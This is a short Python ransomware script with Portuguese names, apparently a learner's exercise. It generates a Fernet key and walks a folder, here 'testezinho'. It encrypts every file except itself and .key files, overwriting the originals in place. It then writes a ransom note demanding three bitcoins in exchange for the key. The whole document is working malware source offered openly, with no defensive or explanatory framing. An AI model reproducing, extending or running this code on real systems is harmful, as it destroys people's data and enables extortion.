from cryptography.fernet import Fernet                        
import os


def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
        
def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista 

def criar_mensagem_resgate():
    with open("Se liga.txt", "w") as f:
        f.write("Seus arquivos foram pro beleleu\n")
        f.write("Envia 3 bitcoins e voce os recupera, envia o comprovante pra x !\n")
        f.write("Quando recebermos,enviaremos a chave para voce recuperar !\n")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("testezinho")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografos!")

if __name__=="__main__":
    main() 